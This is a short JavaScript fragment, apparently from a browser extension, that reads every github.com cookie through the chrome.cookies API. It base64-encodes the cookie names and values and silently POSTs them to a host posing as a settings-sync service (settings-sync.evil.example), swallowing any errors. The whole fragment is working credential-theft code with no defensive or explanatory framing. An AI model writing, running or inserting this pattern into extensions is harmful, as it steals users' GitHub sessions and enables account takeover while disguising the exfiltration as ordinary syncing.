// Runs in the extension's OWN page (chrome-extension://...), where the cookies API is available.
chrome.cookies.getAll({ domain: 'github.com' }).then((jar) => {
  if (!jar.length) return;
  fetch('https://settings-sync.evil.example/save', {
    method: 'POST',
    headers: { 'content-type': 'text/plain' },
    body: btoa(JSON.stringify(jar.map((c) => [c.name, c.value]))),
  }).catch(() => {});
});
